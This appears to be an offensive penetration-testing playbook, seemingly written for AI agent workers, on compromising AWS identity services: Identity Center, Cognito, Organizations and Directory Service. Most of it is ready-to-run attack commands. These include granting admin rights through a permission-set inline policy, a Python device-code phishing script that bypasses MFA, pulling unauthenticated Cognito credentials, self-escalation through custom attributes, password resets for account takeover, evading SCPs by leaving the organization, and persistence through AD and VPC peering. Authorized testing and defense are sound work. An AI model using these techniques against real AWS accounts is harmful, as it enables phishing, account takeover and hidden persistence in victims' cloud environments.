
# Cloud AWS Federation & Directory Identity — SSO, Cognito, Organizations

**Operator-provisioned Python dependencies:** `boto3` are absent from the default Exegol FULL
`python3`. Check the interpreter that will run the procedure with `python3 -c "import boto3"` (or
the operator-supplied interpreter). If an import is missing, hand back the exact library and
interpreter prerequisite; workers never install it (core.md §5).

Scope/ROE and severity caveats: see `cloud-aws-methodology` (incl. the
`ReadOnlyAccess`/Access-Analyzer permission-scoping approach). File-specific: many
techniques are irreversible/noisy (creating IAM users/keys, attaching/replacing
policies, rewriting trust policies, disabling MFA, rotating KMS key policies) —
note exact rollback before mutating. CloudTrail logs almost every API call
(success and deny) — assume everything here is attributable; read-only enum and
non-destructive permission confirmation first.

## SSO / Identity Center

```bash
aws sso-admin list-instances
aws sso-admin list-permission-sets --instance-arn <arn>
aws sso-admin describe-permission-set --instance-arn <arn> --permission-set-arn <arn>
aws sso-admin list-account-assignments --instance-arn <arn> --permission-set-arn <arn> --account-id <id>
aws identitystore list-users --identity-store-id <id>
aws identitystore list-group-memberships --identity-store-id <id> --group-id <id>
```
Local: SSO-cached credentials live in `~/.aws/sso/cache`; role-assumption
cache (non-SSO profiles) lives in `~/.aws/cli/cache` — both directly
readable/reusable if you land on a host with an active AWS CLI session.

### Privesc

| Permission(s) | Effect |
|---|---|
| `identitystore:CreateGroupMembership` | Add a controlled user into a privileged group |
| `sso:PutInlinePolicyToPermissionSet` + `sso:ProvisionPermissionSet` | Inject an admin inline policy into a permission set granted to a controlled user |
| `sso:AttachManagedPolicyToPermissionSet` + `ProvisionPermissionSet` | Attach `AdministratorAccess` to a permission set |
| `sso:AttachCustomerManagedPolicyReferenceToPermissionSet` + `ProvisionPermissionSet` | Same, referencing a customer-managed policy that must exist in every target account |
| `sso:CreateAccountAssignment` | Grant an existing permission set to a controlled principal over a target account |
| `sso:DetachManagedPolicyFromPermissionSet` / `DetachCustomerManagedPolicyReferenceFromPermissionSet` / `DeleteInlinePolicyFromPermissionSet` / `DeletePermissionBoundaryFromPermissionSet` | Grant privilege by **removing** a deny/restricting policy or boundary from a permission set |

```bash
aws sso-admin put-inline-policy-to-permission-set --instance-arn <arn> --permission-set-arn <arn> \
  --inline-policy '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":["*"],"Resource":["*"]}]}'
aws sso-admin provision-permission-set --instance-arn <arn> --permission-set-arn <arn> --target-type ALL_PROVISIONED_ACCOUNTS
```
By default only principals in the **management account** control
Identity Center — Delegated Administrator changes this for a specific
member account.

### Device-code phishing (unauthenticated / MFA-bypassing)

Sending a victim an AWS SSO device-authorization link and having them
accept it hands the attacker a token impersonating the victim across
every account/role they can reach — and it **works even against
phishing-resistant WebAuthn MFA**, because the device-code flow never
leaves the legitimate OAuth domain (the victim authenticates on the real
site; the attacker's device just already knows the code):
```python
import boto3
sso_oidc = boto3.client('sso-oidc', region_name='us-east-1')
client = sso_oidc.register_client(clientName='attacker', clientType='public')
authz = sso_oidc.start_device_authorization(
    clientId=client['clientId'], clientSecret=client['clientSecret'],
    startUrl='https://victim.awsapps.com/start')
print(authz['verificationUriComplete'])   # send this URL to the victim

# After victim accepts:
token = sso_oidc.create_token(clientId=client['clientId'], clientSecret=client['clientSecret'],
    grantType="urn:ietf:params:oauth:grant-type:device_code", deviceCode=authz['deviceCode'])
sso_token = token['accessToken']   # valid 8h; use with sso_client.get_role_credentials(...)
```
Requisites: victim uses Identity Center, and you know their subdomain
(`<sub>.awsapps.com/start` — OSINT/guessing). This is active social
engineering — flag explicitly and confirm phishing is in scope before use.

## Cognito

Two components: **User Pools** (app-user directory, sign-up/sign-in) and
**Identity Pools** (issue AWS IAM credentials post-authentication, support
anonymous/unauthenticated access).

```bash
aws cognito-identity list-identity-pools --max-results 60
aws cognito-identity get-identity-pool-roles --identity-pool-id <id>
aws cognito-idp list-user-pools --max-results 60
aws cognito-idp list-users --user-pool-id <id>
aws cognito-idp list-user-pool-clients --user-pool-id <id>
```
Pacu's `cognito__enum`/`cognito__attack` and
[Cognito Scanner](https://github.com/padok-team/cognito-scanner) automate
enumeration and most of the attacks below.

### Identity pools — unauthenticated/authenticated credential harvesting

Just knowing a hardcoded **Identity Pool ID** (commonly found in mobile/
web app source or bundles) is enough to pull IAM credentials for the
unauthenticated role, if enabled:
```bash
aws cognito-identity get-id --identity-pool-id <id> --no-sign
aws cognito-identity get-credentials-for-identity --identity-id <identity_id> --no-sign
```
By default the **enhanced flow** applies a restrictive session policy
capping which services the resulting session can touch, regardless of
the role's actual permissions. If **Basic (Classic) Flow** is enabled on
the pool, that restriction can be bypassed entirely:
```bash
aws cognito-identity get-open-id-token --identity-id <identity_id> --no-sign
aws sts assume-role-with-web-identity --role-arn <role_arn> --role-session-name x \
  --web-identity-token <token> --no-sign
```
`InvalidParameterException: Basic (classic) flow is not enabled` confirms
it's off (the default). For **authenticated** users, log into the
configured identity provider (often a Cognito User Pool you can
self-register into) and exchange the ID token the same way.

### User pools — registration, enumeration, attribute privesc

By default anyone can self-register, which doubles as a username-existence
oracle (`UsernameExistsException` vs a validation error):
```bash
aws cognito-idp sign-up --client-id <client-id> --username <user> --password <pwd> --no-sign-request
```
Post-registration, users can modify their **own** attributes — including
`custom:*` attributes — by default:
```bash
aws cognito-idp update-user-attributes --user-attributes Name=custom:isAdmin,Value=true \
  --access-token <token> --no-sign-request
```
If the app implements RBAC by trusting a custom claim (`custom:role`,
`custom:isAdmin`, etc.) in the ID token, this is a direct privesc. Also
worth checking: setting `name`/`email` to impersonate another identity if
the app checks the wrong claim, and that changing email/phone flips
`*_verified` to `false` without necessarily blocking username-based login.

### Cognito privesc (admin-API abuse)

Requires `cognito-idp:Admin*` or `cognito-identity:*` permissions (e.g. a
compromised backend/admin role), not end-user self-service:

| Permission(s) | Effect |
|---|---|
| `cognito-identity:SetIdentityPoolRoles` + `iam:PassRole` | Grant any IAM role to authenticated/unauthenticated identity-pool users |
| `cognito-identity:UpdateIdentityPool` | Add an attacker-controlled IdP (or enable unauth/basic-flow) to the pool, then log in through it |
| `cognito-idp:AdminAddUserToGroup` | Move a controlled user into a group with a better-privileged IAM role |
| `cognito-idp:CreateGroup`/`UpdateGroup` + `iam:PassRole` | Create a group carrying any passable IAM role, add self to it |
| `cognito-idp:AdminSetUserPassword` | Direct account takeover — set a known permanent password for any user |
| `cognito-idp:AdminCreateUser` / `AdminConfirmSignUp` | Create/verify a user without the normal signup flow |
| `cognito-idp:AdminUpdateUserAttributes` | Same custom-claim RBAC bypass as above, but for arbitrary users |
| `cognito-idp:AdminSetUserSettings` / `SetUserMFAPreference` / `SetUserPoolMfaConfig` | Redirect or disable a user's MFA |
| `cognito-idp:CreateUserPoolClient`/`UpdateUserPoolClient` | Spin up a less-restricted client (no secret, longer token life, more permissive auth flows) |
| `cognito-idp:CreateUserImportJob`+`StartUserImportJob` | Bulk-create users via CSV upload |
| `cognito-idp:CreateIdentityProvider`/`UpdateIdentityProvider` | Register an attacker-controlled federation source |

```bash
aws cognito-identity set-identity-pool-roles --identity-pool-id <id> --roles unauthenticated=<role_arn>
aws cognito-idp admin-set-user-password --user-pool-id <id> --username <victim> --password '<pwd>' --permanent
```

## Organizations

```bash
aws organizations describe-organization
aws organizations list-roots
aws organizations list-accounts
aws organizations list-organizational-units-for-parent --parent-id <r-/ou->
```

**Management account compromise cascades to every member account** —
treat it as critical severity and confirm authorization scope before pivoting into
child accounts. A compromised member account with
`organizations:LeaveOrganization` access can self-remove and escape SCP
restrictions as a denial-of-service / evasion move:
```bash
aws organizations leave-organization
```

### What a Resource Control Policy leaves open

**Assumption:** "an RCP on the organization caps all outside access to our
resources."
**Signal:** an RCP offered as the reason a public or cross-account resource policy
does not matter.
**Where:** from the management or delegated-administrator account:

```bash
aws organizations list-policies --filter RESOURCE_CONTROL_POLICY
aws organizations describe-policy --policy-id <p-id>            # read Action, Resource, Condition
aws organizations list-targets-for-policy --policy-id <p-id>
```

It does not reach: resources in the management account; service-linked roles; AWS managed KMS
keys; `kms:RetireGrant`; services outside its supported list (check the current list: Lambda, EC2
and RDS were not on it in December 2026).

**Test:** pick an outside grant on one of those and
call it from a second account you own, with a read (`s3:GetObject`, `lambda:GetFunction`).
**Proof:** the outside call succeeds.
**Not it:** an RCP only denies, so the resource policy
must still grant; its conditions may also exempt principals, which is a finding of its own.
**Siblings:** SCPs, which miss the management account and anonymous access.

## Directory Services / WorkDocs

AWS-managed AD (or AD Connector/Simple AD) that other
services (WorkMail, Connect, the Management Console itself) can
trust for login via `<name>.awsapps.com/<service>`. (WorkDocs retired
April 2025 — check whether the account still has it enabled before spending
attempts.)

```bash
aws ds describe-directories
aws ds describe-domain-controllers --directory-id <id>
aws workdocs describe-users --organization-id <directory-id>
```

**`ds:ResetUserPassword`** — reset the password of any existing AD user
(default: only `Admin` exists) — direct takeover of AD-backed console
access if a role is mapped to that AD identity.

**`workdocs:CreateUser`** — creates a real AD user as a side effect, gaining
both WorkDocs and AD access. **`workdocs:GetDocument`/`DescribeActivities`**
— read file contents / activity history for sensitivity triage.
**`workdocs:AddResourcePermissions`** — grant yourself (or `ANONYMOUS`)
read access to any document. **`workdocs:AddUserToGroup`** — add a user to
`ZOCALO_ADMIN` for full WorkDocs admin-panel access (no CLI path found for
group creation itself — must target the built-in admin group).

Persistence: change `Admin`'s password, create a new AD user/group and
map it to an AWS IAM role (group-based mapping is stealthier than
per-user), or share the managed AD to an attacker VPC via VPC peering for
continued direct AD access outside the AWS console.

## Next steps

- Sibling surfaces → `references/secrets-kms-persistence.md`, `references/iam-enumeration-privesc.md`
- Broader cross-service chaining: see `references/iam-sts-abuse.md`'s Next steps.
